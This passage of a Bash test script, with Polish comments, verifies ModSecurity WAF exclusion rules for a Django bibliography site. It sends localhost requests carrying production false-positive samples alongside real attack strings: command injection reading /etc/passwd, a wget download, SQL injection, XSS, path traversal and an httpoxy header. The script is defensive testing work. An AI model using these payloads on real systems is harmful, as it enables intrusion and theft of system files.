# — inaczej test przeszedlby tak samo po skasowaniu reguly 10006, a nawet po
# wylaczeniu calego CRS. To ta sama pulapka, ktora opisano wyzej przy regulach
# wychodzacych: wykluczenie, ktore nic nie wylacza, jest gorsze niz zadne.
CIALO_LOGQL='{"queries":[{"refId":"A","datasource":{"type":"loki","uid":"loki"},"expr":"sum(count_over_time({job=\"docker\", detected_level=~\"critical|debug|error|info|unknown|warn\"} | modsec_src=~\".*\" [1m])) by (detected_level)"}],"from":"now-6h","to":"now"}'

# Zwraca: BLOK (403 albo zerwane polaczenie) / PASS (cokolwiek innego) / BLAD.
strzel_ds_query() {
    local sciezka="$1" kod rc
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        -X POST -H 'Content-Type: application/json' --data "$CIALO_LOGQL" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        echo "BLOK|polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        echo "BLAD|curl $rc"
    elif [ "$kod" = "403" ]; then
        echo "BLOK|HTTP 403 od ModSecurity"
    else
        echo "PASS|HTTP $kod"
    fi
}

echo
printf "%-6s %-46s %s\n" "WYNIK" "ZAPYTANIE LogQL Z GRAFANY (POST)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
for para in "BLOK|kontrola: ten sam payload poza /grafana/|" \
            "PASS|/grafana/api/ds/query nie jest blokowane|grafana/api/ds/query" \
            "PASS|/umami/api/ nie jest blokowane|umami/api/reports" \
            "PASS|/mailpit/api/ nie jest blokowane|mailpit/api/v1/messages" \
            "BLOK|/mailpitx/ (granica wyjatku)|mailpitx/api/v1/messages" \
            "BLOK|/umamix/ (granica wyjatku)|umamix/api/reports" \
            "PASS|/grafana bez ukosnika: 301, nie Django|grafana"; do
    IFS='|' read -r oczek opis sciezka <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    IFS='|' read -r faktyczny szczegol <<< "$(strzel_ds_query "$sciezka")"
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10007: przeplyw OAuth (POST) z petla zwrotna
# --------------------------------------------------------------------------
# DLACZEGO OSOBNO, A NIE JAKO WPISY W TABELCE: `/o/authorize/` jest GET-em
# i tam siedzi, ale pozostale dwa kroki przeplywu sa POST-ami i to wlasnie
# w ich CIELE jedzie `redirect_uri`. Rejestracja klienta (DCR) wysyla go
# dodatkowo jako JSON, wiec ModSecurity widzi argument pod nazwa
# `ARGS:json.redirect_uris.array_0` — inna niz `ARGS:redirect_uri` z GET-a.
#
# To nie jest szczegol formalny, tylko powod ksztaltu reguly 10007: dokladnie
# na tej roznicy nazw rozsypuje sie wykluczenie celowane w argument
# (`ctl:ruleRemoveTargetById=931100;ARGS:redirect_uri`), ktore naprawia
# `/o/authorize/` i `/o/token/`, a rejestracje klienta zostawia na 403.
# Zmierzone 2026-08-07 — i bez tej sekcji regresja w te strone bylaby
# niewidoczna, bo GET z tabelki nadal by przechodzil.
CIALO_TOKEN='grant_type=authorization_code&code=abc123&redirect_uri=http%3A%2F%2F127.0.0.1%3A50603%2Fcallback&client_id=abc&code_verifier=xyz'
CIALO_DCR='{"client_name":"bpp-mcp","redirect_uris":["http://127.0.0.1:50603/callback"],"grant_types":["authorization_code"],"response_types":["code"],"token_endpoint_auth_method":"none"}'

# Zwraca: BLOK (403 albo zerwane polaczenie) / PASS (cokolwiek innego) / BLAD.
strzel_oauth_post() {
    local sciezka="$1" typ="$2" cialo="$3" kod rc
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        -X POST -H "Content-Type: $typ" --data "$cialo" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        echo "BLOK|polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        echo "BLAD|curl $rc"
    elif [ "$kod" = "403" ]; then
        echo "BLOK|HTTP 403 od ModSecurity"
    else
        echo "PASS|HTTP $kod"
    fi
}

echo
printf "%-6s %-46s %s\n" "WYNIK" "PRZEPLYW OAuth Z PETLA ZWROTNA (POST)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
# Ostatni wpis to kontrola granicy — ten sam payload poza `/o/` ma nadal
# dostawac 403, inaczej sekcja przechodzilaby po skasowaniu reguly 10007.
for para in "PASS|/o/token/ — wymiana kodu na token|o/token/|application/x-www-form-urlencoded|$CIALO_TOKEN" \
            "PASS|/o/register/ — DCR z redirect_uris w JSON|o/register/|application/json|$CIALO_DCR" \
            "BLOK|kontrola: to samo cialo JSON poza /o/|bpp/szukaj/|application/json|$CIALO_DCR"; do
    IFS='|' read -r oczek opis sciezka typ cialo <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    IFS='|' read -r faktyczny szczegol <<< "$(strzel_oauth_post "$sciezka" "$typ" "$cialo")"
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10008: lista naglowkow zakazanych polityka (920450)
# --------------------------------------------------------------------------
# DLACZEGO OSOBNO: tabelka PRZYPADKI strzela bez wlasnych naglowkow, a tu caly
# problem jest W NAGLOWKU. 920450 nie patrzy ani na URL, ani na argumenty —
# porownuje NAZWY naglowkow z lista `tx.restricted_headers`.
#
# ZGLOSZENIE 2026-08-07: blokada na `/bpp/rekord/`, czyli na poprawnym adresie
# istniejacego rekordu, wywolana samym naglowkiem `Accept-Charset`. W logach
# WAF-a widac przy tym URI zadania, wiec objaw wskazuje w zupelnie zla strone.
#
# SA DWA SPRAWDZENIA I OBA SA POTRZEBNE. "Accept-Charset przechodzi" nie
# dowodzi niczego samo z siebie — przeszloby tak samo po skasowaniu CALEJ
# reguly 920450. Drugi przypadek pilnuje, ze zdjelismy jedna pozycje z listy,
# a nie cala regule: naglowek `Proxy` (httpoxy, CVE-2016-5385) ma dalej
# blokowac. To ta sama zasada, co przy kontrolach reguly 10007.
echo
printf "%-6s %-46s %s\n" "WYNIK" "NAGLOWKI ZAKAZANE POLITYKA (920450)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
for para in "PASS|Accept-Charset przechodzi (falszywy alarm)|Accept-Charset: utf-8" \
            "BLOK|kontrola: Proxy nadal blokowany (httpoxy)|Proxy: http://198.51.100.7:3128"; do
    IFS='|' read -r oczek opis naglowek <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" -H "$naglowek" \
        "https://$HOST_NAME:$PORT/bpp/rekord/75,7/" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "403" ]; then
        faktyczny="BLOK"; szczegol="HTTP 403 od ModSecurity"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10009: formularze admina schodza w calosci do DetectionOnly
# --------------------------------------------------------------------------
# DLACZEGO OSOBNO: tabelka PRZYPADKI strzela GET-em, a tu cala tresc jedzie
# w CIELE POST-a — i, co wazniejsze, tamta liczy KAZDY kod HTTP jako PASS, wiec
# 403 od ModSecurity przeszloby tam jako sukces.
#
# 2026-08-23 regula zostala rozszerzona z `ctl:ruleRemoveById=932130` na
# `ctl:ruleEngine=DetectionOnly`, bo wyliczanka ID nie nadazala: w jedenascie
# dni strzelily trzy kolejne reguly (932115, 933210, 930110) na dwoch modelach.
# Uzasadnienie i pomiar produkcyjny — w komentarzu przy 10009 w
# defaults/webserver/modsecurity-override.conf.template.
#
# SA TRZY GRUPY I KAZDA PILNUJE CZEGOS INNEGO:
#
#   1. FALSZYWE ALARMY — realne tresci z produkcji, ktore blokowaly redaktorom
#      zapis. Musza przechodzic.
#   2. CENA — realny RCE/SQLi/XSS na formularzu modelu. Te przypadki
#      oczekuja PASS, i to jest ZAMIERZONE. DetectionOnly zdejmuje tam ochrone
#      w calosci; zapisujemy to jako jawny kontrakt, zeby nikt nie odkryl tego
#      przypadkiem i zeby odwrocenie tej decyzji od razu zapalilo sie na czerwono.
#      Endpointy sa za `staff_member_required`, wiec napastnik musi byc juz
#      zalogowanym redaktorem.
#   3. KONTROLE — granica wykluczenia. Same PASS-y nie dowodza NICZEGO,
#      przeszlyby tak samo po wylaczeniu calego CRS. Kontrole pilnuja dwoch
#      rzeczy naraz:
#        a) `/admin/login/` MA dalej blokowac, w obu postaciach (gola i z
#           `?next=/admin/`). To nie formalnosc: gdyby regula celowala
#           w `REQUEST_URI` zamiast `REQUEST_FILENAME`, query string domknalby
#           wzorzec `^/admin/[^/]+/[^/]+/` na formularzu logowania — czyli
#           zdjalby CALY CRS z jedynego anonimowo osiagalnego endpointu admina.
#           Pomiar 2026-08-23: to wlasnie tam leci 338 realnych blokad na 7 dni.
#        b) Poza `/admin/` rodziny regul maja dzialac bez zmian.
#
# CRS 4.29 (2026-09) sam naprawil dwa z tych falszywych alarmow (`..` dla
# 930110, `; type` dla 932115) — kontrole na tych ciagach przestaly blokowac
# i przestaly czegokolwiek dowodzic. Dlatego kontrole granicy biora REALNE
# ataki z tych samych rodzin, ktore kazda wersja CRS ma lapac. Przypadki FP
# zostaja jako regresja na starszych obrazach (tag jest plywajacy).
echo
printf "%-6s %-46s %s\n" "WYNIK" "FORMULARZE ADMINA (DetectionOnly)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
ADMIN_CHANGE='admin/bpp/wydawnictwo_ciagle/105013/change/'
ZWARTE_CHANGE='admin/bpp/wydawnictwo_zwarte/105013/change/'
for para in "PASS|FP 932130: streszczenie 'p < (0,05)'|$ADMIN_CHANGE|streszczenie=wynik istotny (p < (0,05))" \
            "PASS|FP 932130: LaTeX \$(1-\\alpha)\$|$ADMIN_CHANGE|streszczenie=przedzial \$(1-\\alpha)\$ dla n=30" \
            "PASS|FP 932130: \${author} z BibTeksa|admin/bpp/wydawnictwo_ciagle/add/|adnotacje=import: \${author} \${year}" \
            "PASS|FP 932130: changelist '<(1990-2020)'|admin/bpp/wydawnictwo_ciagle/|q=zakres <(1990-2020)" \
            "PASS|FP 932115 prod: '; type 1 diabetes'|$ADMIN_CHANGE|streszczenia-0-streszczenie=; type 1 diabetes mellitus; air pollution; particulate matter" \
            "PASS|FP 933210 prod: akronimy '(X) (Y)'|$ADMIN_CHANGE|streszczenia-0-streszczenie=(PPEQ) (the Polish adaptation of the CAHPS Child Hospital Survey (Child HCAHPS))" \
            "PASS|FP 930110 prod: niedokonczona data '..'|$ADMIN_CHANGE|autorzy_set-7-data_oswiadczenia=.." \
            "PASS|FP 942100 prod: SQLi-FP na zwartym|$ZWARTE_CHANGE|streszczenia-0-streszczenie=cohort of 1=1 matched controls; select group" \
            "PASS|CENA: realne RCE \$(id) na formularzu|$ADMIN_CHANGE|streszczenie=x; cat /etc/passwd; echo \$(id)" \
            "PASS|CENA: realne SQLi na formularzu|$ADMIN_CHANGE|streszczenie=' UNION ALL SELECT NULL,NULL-- a" \
            "PASS|CENA: realny XSS na formularzu|$ADMIN_CHANGE|streszczenie=<script>alert(1)</script>" \
            "BLOK|kontrola: ten sam tekst na /admin/login/|admin/login/|username=wynik istotny (p < (0,05))" \
            "BLOK|kontrola: /admin/login/ z ?next=/admin/|admin/login/?next=/admin/|username=wynik istotny (p < (0,05))" \
            "BLOK|kontrola: realne SQLi na /admin/login/|admin/login/|username=admin' OR 1=1-- a" \
            "BLOK|kontrola: realne RCE na /admin/login/|admin/login/|username=x; cat /etc/passwd; echo \$(id)" \
            "BLOK|kontrola: 932130 poza adminem|bpp/szukaj/|q=wynik istotny (p < (0,05))" \
            "BLOK|kontrola: LFI (930) poza adminem|bpp/szukaj/|q=../../../../etc/passwd" \
            "BLOK|kontrola: RCE ';' (932) poza adminem|bpp/szukaj/|q=; cat /etc/passwd"; do
    IFS='|' read -r oczek opis sciezka cialo <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        -X POST --data-urlencode "$cialo" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "403" ]; then
        faktyczny="BLOK"; szczegol="HTTP 403 od ModSecurity"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10011: tytul raportu multiseek (`suggested-title`, `value`)
# --------------------------------------------------------------------------
# Zgloszenie 2026-09-13: "Szukaj publikacji" na
# stronie jednostki -> 444. Szablon wstawia do `suggested-title` nazwe
# jednostki, a ta brzmi "... [09.2024...] (WBIOTECH)" — `[...]` + `(...)`
# to dla 933210 wywolanie funkcji PHP. Uzasadnienie w komentarzu przy 10011.
#
# TRZY GRUPY, jak przy 10009:
#   1. FALSZYWE ALARMY — oba endpointy zapisujace tytul.
#   2. CENA — rodziny zdjete z tych dwoch pol (RCE, SQLi). Oczekiwany PASS.
#   3. KONTROLE — trzy granice naraz: XSS w tytule DALEJ blokowany (to jedyny
#      realny sink: tytul jest renderowany `|safe`), to samo w INNYM polu tego
#      samego endpointu dalej blokowane, i to samo pole na INNEJ sciezce dalej
#      blokowane. Bez nich PASS-y przeszlyby tak samo po wylaczeniu calego CRS.
#      Kontrole granic biora payload z grupy CENA, nie nazwe jednostki: CRS 4.29
#      przestal lapac `[..] (..)` w 933210, wiec na nowym obrazie tamte
#      kontrole przechodzily, niczego nie dowodzac.
echo
printf "%-6s %-46s %s\n" "WYNIK" "TYTUL RAPORTU MULTISEEK (10011)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
JEDNOSTKA_PROD='Katedra Inżynierii i Technologii Zbóż [09.2024...] (WBIOTECH)'
for para in "PASS|FP 933210 prod: nazwa jednostki '[..] (..)'|bpp/build_search/|suggested-title=$JEDNOSTKA_PROD" \
            "PASS|FP 933210: edycja tytulu w multiseek|bpp/update-multiseek-title/|value=$JEDNOSTKA_PROD" \
            "PASS|CENA: realne RCE w tytule raportu|bpp/build_search/|suggested-title=x; cat /etc/passwd; echo \$(id)" \
            "PASS|CENA: realne SQLi w tytule raportu|bpp/update-multiseek-title/|value=' UNION ALL SELECT NULL,NULL-- a" \
            "BLOK|kontrola: XSS w suggested-title|bpp/build_search/|suggested-title=<script>alert(1)</script>" \
            "BLOK|kontrola: XSS w value|bpp/update-multiseek-title/|value=<script>alert(1)</script>" \
            "BLOK|kontrola: RCE z tytulu w polu jednostka|bpp/build_search/|jednostka=x; cat /etc/passwd; echo \$(id)" \
            "BLOK|kontrola: suggested-title na innej sciezce|bpp/szukaj/|suggested-title=x; cat /etc/passwd; echo \$(id)"; do
    IFS='|' read -r oczek opis sciezka cialo <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        -X POST --data-urlencode "$cialo" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "403" ]; then
        faktyczny="BLOK"; szczegol="HTTP 403 od ModSecurity"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10012: ciasteczko PostHoga z dashboardu Netdaty
# --------------------------------------------------------------------------
# Zgloszenie 2026-09-25: po wizycie w /netdata/ przegladarka
# nie otwiera JUZ ZADNEJ strony serwisu, lacznie z `GET /` — kazde zadanie
# konczy sie 444. Dashboard Netdaty (JS z ich frontendu, DISABLE_TELEMETRY tego
# nie wylacza) ustawia na CALA domene ciasteczko `ph_phc_<klucz>_posthog`
# z JSON-em, w ktorym klucz `$initial_person_info` zaczyna sie od `$in` —
# operator MongoDB dla 942290. Ciasteczko zyje rok, wiec blokada tez.
#
# TRZY GRUPY, jak przy 10009/10011:
#   1. FALSZYWY ALARM — realna wartosc z produkcji (struktura 1:1, identyfikatory
#      podmienione). Zapalala 942290 na CRS 4.25; CRS 4.29 dopisal do wzorca
#      `\b` i sam przestal ja lapac — na nowym obrazie ten przypadek jest juz
#      tylko regresja. Zostaje, bo tag obrazu jest plywajacy i instalacje
#      przechodza na nowy CRS kazda w swoim czasie.
#   2. CENA — realne SQLi w ciasteczku PostHoga przechodzi. Nikt po stronie
#      serwera tego ciasteczka nie czyta, wiec nie ma dokad trafic.
#   3. KONTROLE — ten sam payload co w CENIE, w INNYM ciasteczku, dalej blokuje,
#      a wzorzec nazwy jest zakotwiczony z obu stron (przedrostek/przyrostek nie
#      wystarcza). Bez nich PASS-y przeszlyby tak samo po wylaczeniu calego CRS.
#      Kontrole NIE uzywaja wartosci z produkcji — na CRS 4.29 ona juz nigdzie
#      nie blokuje, wiec kontrola na niej przechodzilaby niczego nie dowodzac.
echo
printf "%-6s %-46s %s\n" "WYNIK" "CIASTECZKO POSTHOGA Z NETDATY (10012)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
PH_NAZWA='ph_phc_hnhlqe6D2Q4IcQNrFItaqdXJAxQ8RcHkPAFAp74pubv_posthog'
PH_WARTOSC='%7B%22%24device_id%22%3A%2200000000-0000-7000-8000-000000000001%22%2C%22distinct_id%22%3A%2200000000-0000-7000-8000-000000000001%22%2C%22%24sesid%22%3A%5B1790320806402%2C%2200000000-0000-7000-8000-000000000002%22%2C1790320794375%5D%2C%22%24initial_person_info%22%3A%7B%22r%22%3A%22https%3A%2F%2Fbpp.example.org%2F__external_auth%2Flogin%2F%3Fnext%3Dhttps%3A%2F%2Fbpp.example.org%2Fnetdata%2Fspaces%2Fbpp%2Frooms%2Flocal%2Foverview%22%2C%22u%22%3A%22https%3A%2F%2Fbpp.example.org%2Fnetdata%2Fspaces%2Fbpp%2Frooms%2Flocal%2Foverview%23metrics_correlation%3Dfalse%26after%3D-900%26before%3D0%22%7D%2C%22%24user_state%22%3A%22anonymous%22%7D'
PH_SQLI="%27%20UNION%20ALL%20SELECT%20NULL%2CNULL--%20a"
for para in "PASS|FP 942290 prod: PostHog z Netdaty na /|$PH_NAZWA=$PH_WARTOSC|" \
            "PASS|FP 942290 prod: to samo na /admin/login/|$PH_NAZWA=$PH_WARTOSC|admin/login/" \
            "PASS|CENA: realne SQLi w ciasteczku PostHoga|$PH_NAZWA=$PH_SQLI|" \
            "BLOK|kontrola: to samo SQLi w sessionid|sessionid=$PH_SQLI|" \
            "BLOK|kontrola: SQLi w csrftoken obok PH|$PH_NAZWA=$PH_WARTOSC; csrftoken=$PH_SQLI|" \
            "BLOK|kontrola: nazwa z przedrostkiem 'x_'|x_$PH_NAZWA=$PH_SQLI|" \
            "BLOK|kontrola: nazwa z przyrostkiem '_x'|${PH_NAZWA}_x=$PH_SQLI|"; do
    IFS='|' read -r oczek opis ciastka sciezka <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" -H "Cookie: $ciastka" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "403" ]; then
        faktyczny="BLOK"; szczegol="HTTP 403 od ModSecurity"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Regula 10013: formularz multiseek (`json`)
# --------------------------------------------------------------------------
# Zgloszenie 2026-11-09: od wejscia CRS 4.30 wyszukiwanie zaawansowane z polem
# "Zakres lat" albo "Data utworzenia" konczy sie 444. Front serializuje wartosc
# zlozona jako tablice JSON w stringu (`"value":"[2017,2022]"`), co jest
# doslownie wzorcem 942550 ("JSON-Based SQL Injection"). Uzasadnienie
# w komentarzu przy 10013.
#
# TRZY GRUPY, jak przy 10009/10011/10012:
#   1. FALSZYWE ALARMY — realne formularze z produkcji (struktura 1:1).
#   2. CENA — rodziny zdjete z `json` (SQLi, RCE). Oczekiwany PASS.
#   3. KONTROLE — XSS w `json` dalej blokowany (wartosci wracaja do strony),
#      to samo w INNYM argumencie tego samego endpointu dalej blokowane,
#      ten sam formularz na INNEJ sciezce (takze innej pod /multiseek/) dalej
#      blokowany. Ostatnia kontrola bierze wartosc z produkcji — dowodzi przy
#      okazji, ze obraz testowy w ogole ma 942550 w wersji, ktora ja lapie
#      (bez tego grupa 1 przechodzilaby niczego nie dowodzac).
echo
printf "%-6s %-46s %s\n" "WYNIK" "FORMULARZ MULTISEEK (10013)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
MS_ZAKRES='{"form_data":[null,{"field":"Nazwisko i imię","operator":"równe","value":"1368"},{"field":"Typ rekordu","operator":"równy","value":"publikacje","prev_op":"and"},["and",{"field":"Zakres lat","operator":"w zakresie","value":"[2017,2022]"}]],"ordering":{"order_0":"2","order_0_dir":"1","order_1":"0","order_2":"0"},"report_type":"1"}'
MS_DATA='{"form_data":[null,{"field":"Data utworzenia","operator":"w zakresie","value":"[\"2026-10-31\",\"2026-11-11\"]"}],"ordering":{"order_0":"2","order_0_dir":"1","order_1":"0","order_2":"0"},"report_type":"0"}'
MS_SQLI='{"form_data":[null,{"field":"Tytuł oryginalny","operator":"zawiera","value":"x'"'"' UNION ALL SELECT NULL,NULL-- a"}],"ordering":{},"report_type":"0"}'
# shellcheck disable=SC2016  # `$(id)` ma NIE byc rozwiniete — to payload
MS_RCE='{"form_data":[null,{"field":"Tytuł oryginalny","operator":"zawiera","value":"x; cat /etc/passwd; echo $(id)"}],"ordering":{},"report_type":"0"}'
MS_XSS='{"form_data":[null,{"field":"Tytuł oryginalny","operator":"zawiera","value":"<script>alert(1)</script>"}],"ordering":{},"report_type":"0"}'
for para in "PASS|FP 942550 prod: Zakres lat|multiseek/live-results/|json=$MS_ZAKRES" \
            "PASS|FP 942550 prod: Data utworzenia|multiseek/results/|json=$MS_DATA" \
            "PASS|FP 942550 prod: eksport|multiseek/export/xlsx/|json=$MS_ZAKRES" \
            "PASS|FP 942550 prod: zapis formularza|multiseek/save_form/|json=$MS_DATA" \
            "PASS|FP 942550 prod: do DjangoQL|multiseek/do-djangoql/|json=$MS_ZAKRES" \
            "PASS|CENA: realne SQLi w wartosci formularza|multiseek/results/|json=$MS_SQLI" \
            "PASS|CENA: realne RCE w wartosci formularza|multiseek/live-results/|json=$MS_RCE" \
            "BLOK|kontrola: XSS w json|multiseek/live-results/|json=$MS_XSS" \
            "BLOK|kontrola: SQLi w name na save_form|multiseek/save_form/|name=' UNION ALL SELECT NULL,NULL-- a" \
            "BLOK|kontrola: json z prod na innej sciezce|bpp/szukaj/|json=$MS_ZAKRES" \
            "BLOK|kontrola: json z prod na /multiseek/reset/|multiseek/reset/|json=$MS_ZAKRES"; do
    IFS='|' read -r oczek opis sciezka cialo <<< "$para"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        -X POST --data-urlencode "$cialo" \
        "https://$HOST_NAME:$PORT/$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"; szczegol="polaczenie zerwane (curl $rc)"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD"; szczegol="curl $rc"
    elif [ "$kod" = "403" ]; then
        faktyczny="BLOK"; szczegol="HTTP 403 od ModSecurity"
    else
        faktyczny="PASS"; szczegol="HTTP $kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$szczegol"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s (%s)\n" \
            "$opis" "$oczek" "$faktyczny" "$szczegol"
        BLEDY=$((BLEDY + 1))
    fi
done

# --------------------------------------------------------------------------
# Reguly 10014-10017: `next` przy logowaniu, /api/v1/whoami/, serwer MCP
# --------------------------------------------------------------------------
# Znalezione 2026-11-09 przy okazji 10013 w audit logu produkcji:
#   10014 — `next=/multiseek/results/?all=1&print=1` -> 932370 (`&print`),
#   10015 — `GET /api/v1/whoami/` -> 932260 (nazwa polecenia w SCIEZCE),
#   10016 — klucz `_meta.claudecode/toolUseId` -> 930120 (`.claude` w nazwie),
#   10017 — DjangoQL w argumencie narzedzia na /mcp/auth -> 942100.
# Uzasadnienia w komentarzach przy regulach.
#
# CRS 4.31 (obraz z 2026-11-28) usunal REQUEST_FILENAME z 932260, czyli sam
# naprawil falszywy alarm, na ktorym stala dawna kontrola "GET
# /api/v1/whoami/x/" — gola sciezka nie ma juz czym sie zapalic. Kontrole 10015
# strzelaja dlatego realnym RCE w query stringu (RCE_932260), na obu sciezkach.
# Zmierzone na CRS 4.30.0 i 4.31.0: zapala sie WYLACZNIE 932260 (plus progowe
# 949110), `found within ARGS:x` — wiec przepuszczenie ktorejkolwiek znaczy, ze
# 10015 zdejmuje cala regule, a nie jedna zmienna. Dokladnej sciezki (`@streq`),
# ktorej na 4.31 nie da sie zmierzyc zadaniem, pilnuje test_waf_whoami_zakres
# w tests/test_makefile.sh. Przypadek FP na 4.31 przechodzi tez bez 10015.
#
# Pola: oczekiwany wynik | opis | metoda | sciezka z query stringiem (juz
# zakodowanym) | typ ciala (-, F = formularz, J = JSON) | cialo.
# Grupy jak wyzej: FP z produkcji, CENA, KONTROLE (inna rodzina na tym samym
# argumencie, ten sam payload w innym argumencie albo na innej sciezce).
echo
printf "%-6s %-46s %s\n" "WYNIK" "LOGOWANIE / WHOAMI / MCP (10014-10017)" "SZCZEGOLY"
printf "%s\n" "----------------------------------------------------------------------------------"
NEXT_PROD='next=%2Fmultiseek%2Fresults%2F%3Fall%3D1%26print%3D1'
NEXT_RCE='next=%2Fx%3B%24%28id%29'
NEXT_SQLI='next=%27%20UNION%20ALL%20SELECT%20NULL%2CNULL--%20a'
RCE_932260='x=wget%20http://example.org/a'
MCP_META='"_meta":{"claudecode/toolUseId":"toolu_01AbCdEfGhIjKlMnOpQrStUv"}'
MCP_DJANGOQL="{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"tools/call\",\"params\":{$MCP_META,\"name\":\"zapytanie_autorzy\",\"arguments\":{\"q\":\"nazwisko in (\\\"Przykładowska\\\", \\\"Kowalski\\\", \\\"Nowak\\\", \\\"Wiśniewska\\\")\"}}}"
